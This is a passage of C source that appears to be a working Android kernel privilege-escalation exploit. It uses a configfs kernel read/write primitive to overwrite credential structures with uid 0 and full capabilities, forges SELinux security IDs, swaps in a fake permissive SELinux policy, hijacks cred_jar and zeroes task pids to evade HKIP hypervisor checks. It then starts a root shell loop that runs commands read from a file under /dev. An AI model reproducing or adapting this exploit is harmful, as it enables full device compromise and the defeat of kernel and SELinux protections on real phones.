                ssize_t rr = read(fd2, (void *)pshm->out, 2000);
                total = (rr > 0) ? (uint32_t)rr : 0;
                pshm->exit_status = (rr < 0) ? 1 : 0;
                close(fd2);
              }
              pshm->out_len = total;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (plain && strncmp(cmd, "rm ", 3) == 0) {
              char *arg = cmd + 3;
              while (*arg == ' ')
                arg++;
              while (*arg == '-') {
                arg++;
                while (*arg && *arg != ' ')
                  arg++;
                while (*arg == ' ')
                  arg++;
              }
              char m[256];
              int ml = 0;
              if (unlink(arg) == 0) {
                ml = snprintf(m, sizeof(m), "rm: %s removed\n", arg);
                pshm->exit_status = 0;
              } else {
                ml = snprintf(m, sizeof(m), "rm: %s failed: %s\n", arg, strerror(errno));
                pshm->exit_status = 1;
              }
              if (ml > 2000)
                ml = 2000;
              memcpy((void *)pshm->out, m, (size_t)ml);
              pshm->out_len = (uint32_t)ml;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (plain && strncmp(cmd, "dd ", 3) == 0) {
              /* native dd: if=/of=/bs=/count= with per-open retry so the first
               * access to a fresh AVC tuple still succeeds after the patcher
               * grants it. */
              char *ifs = NULL, *ofs = NULL, *bss = NULL, *cnts = NULL;
              char *sp = cmd + 3;
              while (*sp) {
                while (*sp == ' ') {
                  sp++;
                }
                if (!*sp) {
                  break;
                }
                char *tok = sp;
                while (*sp && *sp != ' ') {
                  sp++;
                }
                if (*sp) {
                  *sp++ = 0;
                }
                if (strncmp(tok, "if=", 3) == 0) {
                  ifs = tok + 3;
                } else if (strncmp(tok, "of=", 3) == 0) {
                  ofs = tok + 3;
                } else if (strncmp(tok, "bs=", 3) == 0) {
                  bss = tok + 3;
                } else if (strncmp(tok, "count=", 6) == 0) {
                  cnts = tok + 6;
                }
              }
              static unsigned char ddbuf[65536];
              size_t bs = bss ? (size_t)strtoul(bss, NULL, 0) : sizeof(ddbuf);
              if (bs == 0 || bs > sizeof(ddbuf)) {
                bs = sizeof(ddbuf);
              }
              unsigned long long limit = cnts ? strtoull(cnts, NULL, 0) : 0;
              int sfd = -1, dfd = -1;
              for (int att = 0; att < 12 && ifs; att++) {
                sfd = open(ifs, O_RDONLY);
                if (sfd >= 0) {
                  break;
                }
                if (errno != EACCES && errno != EPERM) {
                  break;
                }
                usleep(60000);
              }
              for (int att = 0; att < 12 && ofs; att++) {
                dfd = open(ofs, O_WRONLY | O_CREAT | O_TRUNC, 0644);
                if (dfd >= 0) {
                  break;
                }
                if (errno != EACCES && errno != EPERM) {
                  break;
                }
                usleep(60000);
              }
              unsigned long long done = 0;
              int derr = 0;
              int dst_errno = (dfd < 0) ? errno : 0;
              int bridge = 0;
              if (!ifs || !ofs) {
                derr = EINVAL;
              } else if (sfd < 0) {
                derr = errno;
              } else if (dfd < 0) {
                if (dst_errno == EACCES || dst_errno == EPERM) {
                  bridge = 1; /* dest label writable only by the relay */
                } else {
                  derr = dst_errno;
                }
              }
              if (bridge) {
                /* Stream through the shell-SID relay: worker reads the source
                 * (e.g. a raw block device it alone may open) and hands chunks
                 * to the relay, which writes the destination file. */
                uint32_t req = pshm->blob_req;
                memset((void *)pshm->blob_name, 0, 128);
                for (int i = 0; i < 127 && ofs[i]; i++) {
                  pshm->blob_name[i] = ofs[i];
                }
                pshm->blob_off = 0xffffffffu;
                pshm->blob_len = 0;
                pshm->blob_req = ++req;
                int ok = 0;
                for (int t = 0; t < 3000; t++) {
                  if (pshm->blob_done == req) {
                    ok = 1;
                    break;
                  }
                  usleep(1000);
                }
                if (!ok) {
                  derr = ETIMEDOUT;
                } else if (pshm->blob_err) {
                  derr = pshm->blob_err;
                }
                unsigned long long off = 0;
                while (!derr) {
                  ssize_t rn = read(sfd, ddbuf, bs);
                  if (rn < 0) {
                    derr = errno;
                    break;
                  }
                  if (rn == 0) {
                    break;
                  }
                  ssize_t pos = 0;
                  while (pos < rn && !derr) {
                    uint32_t chunk = (uint32_t)(rn - pos);
                    if (chunk > sizeof(pshm->blob_data)) {
                      chunk = sizeof(pshm->blob_data);
                    }
                    memcpy((void *)pshm->blob_data, ddbuf + pos, chunk);
                    pshm->blob_off = (uint32_t)off;
                    pshm->blob_len = chunk;
                    pshm->blob_req = ++req;
                    ok = 0;
                    for (int t = 0; t < 3000; t++) {
                      if (pshm->blob_done == req) {
                        ok = 1;
                        break;
                      }
                      usleep(1000);
                    }
                    if (!ok) {
                      derr = ETIMEDOUT;
                      break;
                    }
                    if (pshm->blob_err) {
                      derr = pshm->blob_err;
                      break;
                    }
                    off += chunk;
                    pos += chunk;
                    if (limit && off >= limit * (unsigned long long)bs) {
                      break;
                    }
                  }
                  done = off;
                  if (limit && off >= limit * (unsigned long long)bs) {
                    break;
                  }
                }
                pshm->blob_off = 0xfffffffdU;
                pshm->blob_len = 0;
                pshm->blob_req = ++req;
                for (int t = 0; t < 3000; t++) {
                  if (pshm->blob_done == req) {
                    break;
                  }
                  usleep(1000);
                }
              } else if (!derr) {
                for (;;) {
                  ssize_t rn = read(sfd, ddbuf, bs);
                  if (rn < 0) {
                    derr = errno;
                    break;
                  }
                  if (rn == 0) {
                    break;
                  }
                  ssize_t off = 0;
                  while (off < rn) {
                    ssize_t wn = write(dfd, ddbuf + off, (size_t)(rn - off));
                    if (wn <= 0) {
                      derr = errno;
                      break;
                    }
                    off += wn;
                  }
                  if (derr) {
                    break;
                  }
                  done += (unsigned long long)rn;
                  if (limit && done >= limit * (unsigned long long)bs) {
                    break;
                  }
                }
              }
              if (sfd >= 0) {
                close(sfd);
              }
              if (dfd >= 0) {
                close(dfd);
              }
              char m[160];
              int ml =
                  derr ? snprintf(m, sizeof(m), "dd: error %d after %llu\n", derr, done)
                       : snprintf(m, sizeof(m), "dd: %llu bytes\n", done);
              if (ml > 0) {
                if (ml > 2000) {
                  ml = 2000;
                }
                memcpy((void *)pshm->out, m, (size_t)ml);
              }
              pshm->out_len = (ml > 0) ? (uint32_t)ml : 0;
              pshm->exit_status = derr ? 1 : 0;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (strncmp(cmd, "klog", 4) == 0 && (cmd[4] == 0 || cmd[4] == ' ')) {
              /* Tail of the kernel ring buffer; only the init domain holds
               * CAP_SYSLOG, so this is the one way to see HKIP oopses.
               * Prefer the last BUG/oops block over the very tail. */
              static char kb[1 << 20];
              int n = (int)syscall(116 /* SYS_syslog */, 3, kb, (int)sizeof(kb));
              const char *src = kb;
              int len = n;
              if (n > 0) {
                const char *keys[] = {
                    "kernel BUG at", "Internal error", "Unable to handle",
                    "hkip_set_bit",  "HKIP",           "BUG:"};
                const char *best = NULL;
                for (unsigned k = 0; k < sizeof(keys) / sizeof(keys[0]) && !best; k++) {
                  const char *p = kb;
                  int kl = (int)strlen(keys[k]);
                  while ((p = strstr(p, keys[k])) != NULL) {
                    best = p;
                    p += kl;
                  }
                }
                if (best) {
                  int shift = -400;
                  if (cmd[4] == ' ') {
                    shift = (int)strtol(cmd + 5, NULL, 0);
                  }
                  src = best + shift;
                  if (src < kb) {
                    src = kb;
                  }
                  if (src > kb + n) {
                    src = kb + n;
                  }
                  len = (int)(kb + n - src);
                  if (len > 1900) {
                    len = 1900;
                  }
                } else if (n > 1900) {
                  src = kb + n - 1900;
                  len = 1900;
                }
              }
              if (n <= 0) {
                src = "klog: denied\n";
                len = (int)strlen(src);
              }
              if (len > 1900) {
                len = 1900;
              }
              memcpy((void *)pshm->out, src, (size_t)len);
              pshm->out_len = (uint32_t)len;
              pshm->exit_status = (n > 0) ? 0 : 1;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (strcmp(cmd, "id") == 0) {
              char m[128];
              int ml = snprintf(m, sizeof(m), "uid=%u gid=%u euid=%u egid=%u\n", getuid(),
                                getgid(), geteuid(), getegid());
              if (ml > 0) {
                if (ml > 2000) {
                  ml = 2000;
                }
                memcpy((void *)pshm->out, m, ml);
              }
              pshm->out_len = (ml > 0) ? (uint32_t)ml : 0;
              pshm->exit_status = 0;
              pshm->out_done = lastc;
              native_done = 1;
            } else if (strcmp(cmd, "attr") == 0 || strcmp(cmd, "ctx") == 0) {
              char m[128];
              int ml = snprintf(m, sizeof(m), "uid=%u euid=%u gid=%u attr=", getuid(),
                                geteuid(), getgid());
              int fd2 = open("/proc/self/attr/current", O_RDONLY);
              if (fd2 >= 0 && ml > 0 && ml < 100) {
                ssize_t rr = read(fd2, m + ml, sizeof(m) - (size_t)ml - 1);
                if (rr > 0) {
                  ml += (int)rr;
                  m[ml] = 0;
                }
                close(fd2);
              } else {
                ml = snprintf(m, sizeof(m), "attr: open failed\n");
              }
              if (ml > 2000) {
                ml = 2000;
              }
              memcpy((void *)pshm->out, m, (size_t)ml);
              pshm->out_len = (uint32_t)ml;
              pshm->exit_status = 0;
              pshm->out_done = lastc;
              native_done = 1;
            }
            if (native_done) {
              continue;
            }
            /* Arbitrary shell lines run in the relay (uid 0, shell domain):
             * the init worker itself may not exec /system/bin/sh. */
            {
              uint32_t req = pshm->run_req;
              for (int i = 0; i < 511; i++) {
                pshm->run_cmd[i] = cmd[i];
              }
              pshm->run_cmd[511] = 0;
              pshm->run_len = 0;
              pshm->run_rc = 127;
              pshm->run_req = ++req;
              int ok = 0;
              for (int t = 0; t < 6000; t++) {
                if (pshm->run_done == req) {
                  ok = 1;
                  break;
                }
                usleep(5000);
              }
              uint32_t total = 0;
              if (ok) {
                total = pshm->run_len;
                if (total > 2000) {
                  total = 2000;
                }
                if (total) {
                  memcpy((void *)pshm->out, (const void *)pshm->run_out, total);
                }
                pshm->exit_status = pshm->run_rc;
              } else {
                pshm->exit_status = 124; /* timeout */
              }
              pshm->out_len = total;
              pshm->out_done = lastc;
            }
          } else {
            usleep(5000);
          }
        }
      }
      if (pg[0] >= 0) {
        ssize_t gr = read(pg[0], &go, 1);
        (void)gr;
        close(pg[0]);
      }
      pr_info("fk3: worker awake go=%c uid=%u euid=%u\n", go, getuid(), geteuid());
      fsync(1);
      if (go == 'G') {
        /* execve keeps the same task/pid, so the HKIP bit enrolled by the
         * unshare commit survives; no fork -> no hkip_init_task HVC for a
         * foreign pid.  The proof command uses shell builtins only (read /
         * case / echo + redirection), so it needs no fork either. */
        execl("/system/bin/sh", "sh", "-c",
              "mkdir -p /dev/.hagisk_dev; chmod 777 /dev/.hagisk_dev; "
              "echo START > /dev/.hagisk_dev/ROOT_SUCCESS; "
              "while read -r k v; do case \"$k\" in "
              "Uid:) echo \"UID=$v\" >> /dev/.hagisk_dev/ROOT_SUCCESS;; "
              "Gid:) echo \"GID=$v\" >> /dev/.hagisk_dev/ROOT_SUCCESS;; "
              "esac; done < /proc/self/status; "
              "cd /data 2>/dev/null && echo CD_DATA_OK "
              ">> /dev/.hagisk_dev/ROOT_SUCCESS; "
              "/system/bin/id > /dev/.hagisk_dev/fork_id.txt 2>&1; "
              "echo FORK_RC=$? >> /dev/.hagisk_dev/ROOT_SUCCESS; "
              "echo END >> /dev/.hagisk_dev/ROOT_SUCCESS; "
              ": > /dev/.hagisk_dev/su.out; chmod 666 /dev/.hagisk_dev/su.out; "
              ": > /dev/.hagisk_dev/su.cmd; chmod 666 /dev/.hagisk_dev/su.cmd; "
              "seen=0; while true; do "
              "n=$(wc -l < /dev/.hagisk_dev/su.cmd 2>/dev/null); "
              "[ -z \"$n\" ] && n=0; "
              "if [ \"$n\" -gt \"$seen\" ]; then "
              "sed -n \"$((seen+1)),${n}p\" /dev/.hagisk_dev/su.cmd "
              "> /dev/.hagisk_dev/su.pending; "
              "while IFS= read -r c; do "
              "echo \"## $c\" >> /dev/.hagisk_dev/su.out; "
              "/system/bin/sh -c \"$c\" >> /dev/.hagisk_dev/su.out 2>&1; "
              "echo \"## rc=$?\" >> /dev/.hagisk_dev/su.out; "
              "done < /dev/.hagisk_dev/su.pending; seen=$n; fi; sleep 1; done",
              (char *)NULL);
        pr_info("fk3: exec errno=%d\n", errno);
        fsync(1);
      }
      for (;;) {
        pause();
      }
    }

    if (pw[1] >= 0) {
      close(pw[1]);
    }
    if (pg[0] >= 0) {
      close(pg[0]);
    }
    struct fk3_ready rr;
    memset(&rr, 0, sizeof(rr));
    ssize_t rr_ret = -1;
    if (pw[0] >= 0) {
      rr_ret = read(pw[0], &rr, sizeof(rr));
      close(pw[0]);
    }
    pr_info("fk3: parent_fork=%d(%d) ready=%zd pid=%d unshare=%d(%d)\n", (int)w,
            fork_errno, rr_ret, (int)rr.pid, (int)rr.ur_ret, (int)rr.ur_errno);

    int patched = 0;
    uint64_t readback_uid = 0xdeadbeef;
    uint64_t orig_sec = 0;
    uintptr_t fobj_p = page_base + 0x2200;
    if (rr_ret == (ssize_t)sizeof(rr) && rr.pid > 0) {
      uint64_t real_jar = 0;
      configfs_read_once(fd, canon_addr(CRED_JAR_SYM), &real_jar, sizeof(real_jar));
      uintptr_t fobj = fobj_p;
      configfs_read_once(fd, fobj + CRED_SECURITY_OFF, &orig_sec, sizeof(orig_sec));
      /* The worker has to reach gid 0 through setresgid(), which
       * requires the inherited (shell) security blob again afterwards.  Stash
       * the pre-SVC_SID pointer in our page so the worker can restore it. */
      if (orig_sec && (orig_sec >> 48) == 0xffffULL) {
        configfs_write_once(fd, page_base + 0x2600, &orig_sec, sizeof(orig_sec));
        pr_info("gid0: stashed original security=%016llx\n",
                (unsigned long long)orig_sec);
      }
      uint64_t hdr[3] = {0, 0, 0};
      configfs_read_once(fd, fobj, hdr, sizeof(hdr));
      pr_info("fk3: fobj usage=%u uid=%u uid2=%u\n", (unsigned)hdr[0],
              (unsigned)(hdr[0] >> 32), (unsigned)hdr[1]);
      /* Did the fake jar actually deliver fobj as the worker's live cred?  This
       * is the one measurement that decides whether the whole hand-off is worth
       * keeping, and stdout did not survive the last reboot. */
      gid0_dbg("P FOBJ usage=%u uid=%u gid=%u suid=%u\n", (unsigned)hdr[0],
               (unsigned)(hdr[0] >> 32), (unsigned)(uint32_t)hdr[1],
               (unsigned)(hdr[1] >> 32));
      uint64_t caps = 0x000001ffffffffffULL;
      uint64_t init_ns = 0;
      configfs_read_once(fd, canon_addr(INIT_CRED) + CRED_USER_NS_OFF, &init_ns,
                         sizeof(init_ns));
      uint32_t big = 0x40000000u;
      configfs_write_once(fd, fobj + CRED_UID_OFF, &big, 4);
      configfs_write_once(fd, fobj + CRED_CAP_INHERITABLE_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_PERMITTED_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_EFFECTIVE_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_BSET_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_AMBIENT_OFF, &caps, 8);
      if (init_ns) {
        configfs_write_once(fd, fobj + CRED_USER_NS_OFF, &init_ns, 8);
      }
      uint64_t z4 = 0;
      /* GIDPATCH (measured, run of 2026-11-30, build 8a0a4d09): zeroing the gid
       * family straight on the page cred DOES give the worker gid 0 -- the dump
       * read back uid=0 gid=0 with 000001ffffffffff in all five cap words -- but
       * it also makes every later credential syscall fatal: with cred.gid==0
       * while hkip_gid_root_bits[pid] is still clear, hkip_check_gid_root()
       * (critdata.c:117) hits its "GID root escalation!" branch, force_sig's
       * SIGKILL and returns -EPERM, so the worker dies inside setresgid()
       * before it can report anything (gid0_stage stayed 0 and /proc/<worker>
       * vanished -- pshm's zeros are its initial values, not results).
       * Default is therefore OFF: leave gid as the userns gave it (65534, i.e.
       * non-root) so the HKIP checks pass, fork the relay BEFORE any commit,
       * and let the relay's per-connection child take gid 0 through the
       * legitimate setresgid->commit_creds->hkip_update_gid_root path once
       * hvc3 has made the policy permissive.  MRX_GIDPATCH=1 restores the
       * direct write for the pid-0 fork experiment. */
      int gid_patch = getenv("MRX_GIDPATCH") && strcmp(getenv("MRX_GIDPATCH"), "0") != 0;
      ssize_t u4, uc, u14, u1c, g8, g10, g18, g20;
      u4 = configfs_write_once(fd, fobj + 0x04, &z4, 4);
      uc = configfs_write_once(fd, fobj + 0x0c, &z4, 4);
      u14 = configfs_write_once(fd, fobj + 0x14, &z4, 4);
      u1c = configfs_write_once(fd, fobj + 0x1c, &z4, 4);
      g8 = g10 = g18 = g20 = 0;
      if (gid_patch) {
        g8 = configfs_write_once(fd, fobj + 0x08, &z4, 4);
        g10 = configfs_write_once(fd, fobj + 0x10, &z4, 4);
        g18 = configfs_write_once(fd, fobj + 0x18, &z4, 4);
        g20 = configfs_write_once(fd, fobj + 0x20, &z4, 4);
      }

      uint64_t ns_back = 0;
      configfs_read_once(fd, fobj + 0x88, &ns_back, 8);
      configfs_read_once(fd, fobj + 0x04, &readback_uid, 8);
      pr_info("fk3: patch gidpatch=%d uid=%zd/%zd/%zd/%zd gid=%zd/%zd/%zd/%zd "
              "userns=%016llx want=%016llx uidgid_back=%016llx\n",
              gid_patch, u4, uc, u14, u1c, g8, g10, g18, g20,
              (unsigned long long)ns_back, (unsigned long long)init_ns,
              (unsigned long long)readback_uid);
      {
        /* Full field dump of the cred we are about to hand to the kernel: the
         * r1 alias fix, the gid route and the relay fork all depend on these
         * offsets being right, and exp.log is the only channel that survives
         * the fabricated-sid window. */
        uint64_t cd[18];
        memset(cd, 0, sizeof(cd));
        ssize_t cr = configfs_read_once(fd, fobj, cd, sizeof(cd));
        pr_info("fk3: cred_dump rd=%zd usage=%u uid=%u gid=%u suid=%u sgid=%u "
                "euid=%u egid=%u fsuid=%u fsgid=%u\n",
                cr, (uint32_t)cd[0], (uint32_t)(cd[0] >> 32), (uint32_t)cd[1],
                (uint32_t)(cd[1] >> 32), (uint32_t)cd[2], (uint32_t)(cd[2] >> 32),
                (uint32_t)cd[3], (uint32_t)(cd[3] >> 32), (uint32_t)cd[4]);
        pr_info("fk3: cred x28=%016llx x30=%016llx x38=%016llx x40=%016llx "
                "x48=%016llx\n",
                (unsigned long long)cd[5], (unsigned long long)cd[6],
                (unsigned long long)cd[7], (unsigned long long)cd[8],
                (unsigned long long)cd[9]);
        pr_info("fk3: cred x50=%016llx x58=%016llx x60=%016llx x68=%016llx "
                "x70=%016llx sec=%016llx x80=%016llx ns=%016llx\n",
                (unsigned long long)cd[10], (unsigned long long)cd[11],
                (unsigned long long)cd[12], (unsigned long long)cd[13],
                (unsigned long long)cd[14], (unsigned long long)cd[15],
                (unsigned long long)(cd[16] & 0xffffffffULL),
                (unsigned long long)(cd[16] >> 32));
      }
      patched = (u4 > 0 && u14 > 0);
    }
    /* What the fork gate will actually see, measured rather than inferred. */
    if (svc_mode && pshm && rr.pid > 0) {
      hkip_selftest(fd);
      hkip_report(fd, "worker_pre_go", (int)rr.pid);
      hkip_report(fd, "parent", getpid());
      /* The global task-list walk plus pid0_find_nr()'s arbitrary-pointer
       * scan has twice ended in kernel_panic,bug (last marker P PRE_FINDTASK,
       * P FINDTASK never reached).  It is only needed if the plain fork is
       * refused, so keep it opt-in until the lookup is made fault-safe. */
      const char *p0e = getenv("MRX_PID0_SCAN");
      if (p0e && strcmp(p0e, "1") == 0) {
        struct hvc_rw h = {.fd = fd, .blk = (uintptr_t)~0ULL};
        gid0_dbg("P PRE_FINDTASK worker=%d\n", (int)rr.pid);
        uintptr_t T = hvc_find_task(&h, (int)rr.pid);
        uintptr_t nra = T ? pid0_find_nr(&h, T, (int)rr.pid) : 0;
        gid0_dbg("P FINDTASK task=%016llx nr=%016llx\n", (unsigned long long)T,
                 (unsigned long long)nra);
        uint32_t chk = 0, tpid = 0;
        if (nra)
          hvc_read_at(&h, nra, &chk, 4);
        if (T)
          hvc_read_at(&h, T + TS_PID_OFF, &tpid, 4);
        pr_info("pid0: task=%016llx nr_addr=%016llx nr_read=%u task_pid_read=%u "
                "want=%d\n",
                (unsigned long long)T, (unsigned long long)nra, (unsigned)chk,
                (unsigned)tpid, (int)rr.pid);
        fsync(1);
        if (nra && chk == (uint32_t)rr.pid) {
          pshm->pid0_nr_addr = nra;
          pshm->pid0_task = T;
          pshm->pid0_ready = 1;
        }
      } else {
        gid0_dbg("P PID0_SCAN_SKIPPED\n");
      }
    }
    /* Let the worker fork the relay now that fobj carries uid 0; otherwise the
     * relay inherits a private copy of the pre-patch cred (uid 65534). */
    if (svc_mode && pshm) {
      pshm->gid0_orig_sec = orig_sec;
      pshm->gid0_stage = 0;
      pshm->go = 1;
      pr_info("fk3: go uid=%u gid=%u (worker starts gid0 hand-off)\n", getuid(),
              getgid());
      fsync(1);
    }

    if (svc_mode && patched && pshm) {
      unsigned svc_sid = 810; /* u:r:vold:s0: /data dir+file read, exec */
      const char *sv = getenv("SVC_SID");
      if (sv && *sv) {
        svc_sid = (unsigned)strtoul(sv, NULL, 0);
      }
      /* The fabricated task_security_struct is referenced by cred->security.
       * Keep it in the persistent .bss scratch too: even if the worker is
       * SIGKILLed by init's adbd cgroup kill, this memory is never freed, so
       * no put_cred_rcu -> security_cred_free -> kfree(page) can happen. */
      uintptr_t scratch = hvc3_scratch(fd);
      uintptr_t tsec = scratch ? (scratch + SCR_TSEC_OFF) : (page_base + 0x2400);
      /* SVC_FINAL_INIT=1: keep the fake blob (all u32 = svc_sid) as the final
       * cred->security instead of restoring the inherited shell blob, so the
       * relay/worker stay in that domain.  With svc_sid=73 this yields
       * u:r:init:s0; exec_sid==sid also forces init on execve (no transition
       * to shell).  Default keeps the old shell-SID behaviour. */
      const char *env_fi = getenv("SVC_FINAL_INIT");
      int keep_final_sid = env_fi && strcmp(env_fi, "0") != 0;
      /* wait until the worker's shell-SID relay has forked (its creds are a
       * copy taken before we switch fobj->security). */
      pr_info("rootsvc: relay_ready=%u, installing sid=%u\n", (unsigned)pshm->relay_ready,
              svc_sid);
      fsync(1);
      /* Policy facts verified from the shipped CIL:
       *   - init has ZERO (file ... execute_no_trans) allow rules for any type
       *   - there is no (type_transition init <x> process init)
       * So an init-domain execve only passes because hvc3_fake_policydb
       * (below) redirects selinux_state.policy to our fake policydb whose
       * permissive_map covers EVERY type: the kernel still performs the real
       * type_transitions, but every landing domain computes permissive.
       * exec_sid=0 here: no transition override -- children follow the real
       * type_transitions (shell/toolbox), whose DISPLAY names hvc3 renames
       * via the fake policydb's sym_val_to_name[SYM_TYPES] copy when
       * SVC_CTX_NAME is on (see hvc3_custom_ctx). */
      uint32_t lbs_cred = 0;
      configfs_read_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x2621088ULL), &lbs_cred,
                         sizeof(lbs_cred));
      if (lbs_cred > 0x28) {
        lbs_cred = 0;
      }
      unsigned char blob[0x40];
      memset(blob, 0, sizeof(blob));
      put32(blob, lbs_cred + 0, svc_sid); /* osid     */
      put32(blob, lbs_cred + 4, svc_sid); /* sid      */
      put32(blob, lbs_cred + 8, 0);       /* exec_sid */
      configfs_write_once(fd, tsec, blob, sizeof(blob));
      pr_info("rootsvc: tsec blob lbs=%u osid/sid=%u exec_sid=0\n", lbs_cred, svc_sid);
      fsync(1);
      uint64_t tsp = (uint64_t)tsec;
      configfs_write_once(fd, fobj_p + 0x78, &tsp, sizeof(tsp));
      /* Immortalize the fake cred: prepare_creds() below resets usage, but if
       * anything kills this task before that, put_cred() must never reach
       * security_cred_free()/kfree() on our blob. */
      uint32_t immortal = 0x40000000u;
      ssize_t iw = configfs_write_once(fd, fobj_p, &immortal, sizeof(immortal));
      if (iw != (ssize_t)sizeof(immortal) && scratch) {
        /* Cannot pin the cred: fall back to the old held-page blob so kfree
         * would at least hit a page (no better), and keep going. */
        uintptr_t ptsec = page_base + 0x2400;
        configfs_write_once(fd, ptsec, blob, sizeof(blob));
        uint64_t pts = (uint64_t)ptsec;
        configfs_write_once(fd, fobj_p + 0x78, &pts, sizeof(pts));
        tsec = ptsec;
        tsp = pts;
        pr_warning("rootsvc: cred usage write failed -> page-tsec (UNSAFE)\n");
      }
      pr_info("rootsvc: tsec=%016llx immortal_usage=0x%x (write=%zd)\n",
              (unsigned long long)tsec, immortal, (ssize_t)iw);

      /* Scan sidtab safely to obtain exact runtime SIDs */
      struct resolved_sids rs;
      scan_sidtab(fd, &rs);

      pshm->svc_go = 1;
      pr_success("rootsvc: service sid=%u installed (uid=0, relay+worker)\n", svc_sid);
      fsync(1);
      /* pid-0 fork window service.  The worker forked the relay as soon as
       * pshm->go was set and only raises pid0_req if that plain fork() was
       * refused (hkip_check_xid_root inside copy_process, fork.c:2051), so the
       * request is pending well before this point and the window itself stays
       * open only for the worker's single fork().  task_pid_nr() resolves
       * through pid->numbers[init_pid_ns.level] while the tasks walk matched
       * task->pid, so both are zeroed; each write is read back and the original
       * values are restored before returning. */
      if (pshm->pid0_ready && wait_u32(&pshm->pid0_req, 1, 6000)) {
        struct hvc_rw h = {.fd = fd, .blk = (uintptr_t)~0ULL};
        uintptr_t nra = (uintptr_t)pshm->pid0_nr_addr;
        uintptr_t T = (uintptr_t)pshm->pid0_task;
        uint32_t zero = 0, want = (uint32_t)rr.pid;
        gid0_dbg("P PID0_PRE_ZERO nr=%016llx task=%016llx want=%d\n",
                 (unsigned long long)nra, (unsigned long long)T, (int)want);
        hvc_write_at(&h, nra, &zero, 4);
        if (T)
          hvc_write_at(&h, T + TS_PID_OFF, &zero, 4);
        uint32_t v1 = 0xdead, v2 = 0xdead;
        hvc_read_at(&h, nra, &v1, 4);
        if (T)
          hvc_read_at(&h, T + TS_PID_OFF, &v2, 4);
        pr_info("pid0: zeroed nr=%u task_pid=%u (want 0/0)\n", (unsigned)v1,
                (unsigned)v2);
        fsync(1);
        gid0_dbg("P PID0_ZEROED nr=%u task_pid=%u\n", (unsigned)v1, (unsigned)v2);
        pshm->pid0_zeroed = 1;
        int rel = wait_u32(&pshm->pid0_released, 1, 6000);
        hvc_write_at(&h, nra, &want, 4);
        if (T)
          hvc_write_at(&h, T + TS_PID_OFF, &want, 4);
        uint32_t c1 = 0, c2 = 0;
        hvc_read_at(&h, nra, &c1, 4);
        if (T)
          hvc_read_at(&h, T + TS_PID_OFF, &c2, 4);
        pr_info("pid0: released=%d restored nr=%u task_pid=%u (want %d)\n", rel,
                (unsigned)c1, (unsigned)c2, (int)rr.pid);
        fsync(1);
        gid0_dbg("P PID0_RESTORED rel=%d nr=%u task_pid=%u\n", rel, (unsigned)c1,
                 (unsigned)c2);
        pshm->pid0_restored = 1;
      }
      {
        /* Drive the two-phase cred_jar hand-off -- ONLY in MRX_LEGIT_SG mode.
         * With the default early relay fork the worker never allocates a cred
         * while cred_jar is hijacked, so the global fake cache is not needed at
         * all; in the previous run that arm stayed open for ~19 s (usleep(100)
         * sleeps ~190us on this device), during which any other CPU's
         * fork/execve cred allocation walked our bogus cpu_slab. */
        const char *ls2 = getenv("MRX_LEGIT_SG");
        int legit_sg = ls2 && strcmp(ls2, "0") != 0;
        uint64_t real_jar = 0;
        uintptr_t fobj2 = page_base + FAKE_FOBJ2_OFF;
        int armed = 0;
        if (!legit_sg) {
          pr_info("rootsvc: fake-jar hand-off skipped (MRX_LEGIT_SG off)\n");
          pshm->gid_sec_restored = 1;
        } else {
        double t0 = now_ms();
        while (now_ms() - t0 < 6000 && pshm->gid0_stage < 2)
          usleep(200);
        pr_info("rootsvc: worker stage=%u setresgid=%d(%d) setgroups=%d(%d) "
                "ng=%d uid=%u gid=%u\n",
                (unsigned)pshm->gid0_stage, (int)pshm->gid0_sg,
                (int)pshm->gid0_sge, (int)pshm->gid0_gr, (int)pshm->gid0_gre,
                (int)pshm->gid0_ng, (unsigned)pshm->gid0_uid,
                (unsigned)pshm->gid0_gid);
        fsync(1);
        gid0_dbg("P ARM_PRE fobj=%016zx fobj2=%016zx sg=%d gr=%d\n", fobj_p,
                 fobj2, (int)pshm->gid0_sg, (int)pshm->gid0_gr);
        armed = gid0_arm_fake_jar(fd, &real_jar, fobj2);
        if (armed) {
          /* signal FIRST: no log/fsync between arm and gid_r1 -- the
           * window stays open until the worker's cred is allocated and
           * restored below. */
          pshm->gid_r1 = 1;
          gid0_dbg("P ARM_DONE real_jar=%016llx\n", (unsigned long long)real_jar);
          pr_info("rootsvc: arm=%d real_jar=%016llx orig_sec=%016llx\n", armed,
                  (unsigned long long)real_jar, (unsigned long long)orig_sec);
          if (keep_final_sid) {
            uint64_t tsp2 = (uint64_t)tsec;
            configfs_write_once(fd, fobj2 + 0x78, &tsp2, sizeof(tsp2));
            uint64_t rj = real_jar;
            configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &rj, sizeof(rj));
            pr_success("rootsvc: fobj->security=tsec sid=%u (instant rj restore)\n",
                       svc_sid);
            if (!wait_u32(&pshm->gid_r1_done, 1, 1500))
              pr_warning("rootsvc: r1 not done within 1.5s, restoring jar now\n");
            /* The r1 commit rewrote the cred it allocated.  fobj2 is that
             * object when the fake jar won the race, so re-install the sid
             * blob and the immortal usage THERE; fobj is dead but stays
             * referenced by nothing, and its usage is still immortal. */
            uint64_t tsp3 = (uint64_t)tsec;
            configfs_write_once(fd, fobj2 + 0x78, &tsp3, sizeof(tsp3));
            configfs_write_once(fd, fobj2, &immortal, sizeof(immortal));
            gid0_dbg("P PIN1 fobj2 sec=%016llx usage=%08x\n",
                     (unsigned long long)tsec, immortal);
            pr_success("rootsvc: live cred pinned tsec=%016llx usage=0x%x\n",
                       (unsigned long long)tsec, immortal);
            pshm->gid_sec_restored = 1;
            pshm->gid_r2 = 1;
            if (!wait_u32(&pshm->gid_r2_done, 1, 4000))
              pr_warning("rootsvc: r2 ack missing\n");
            pr_info("rootsvc: init-mode r2 real-cred commit rs=%d uid=%u\n",
                    (int)pshm->gid0_rs, (unsigned)pshm->gid0_uid);
          } else {
            /* Tight poll: the fake-jar window stays open until r1_done +
             * restore; a foreign CPU allocating a cred here walks the fake
             * cpu_slab and panics.  100us granularity, not 5ms. */
            if (!wait_u32(&pshm->gid_r1_done, 1, 1500))
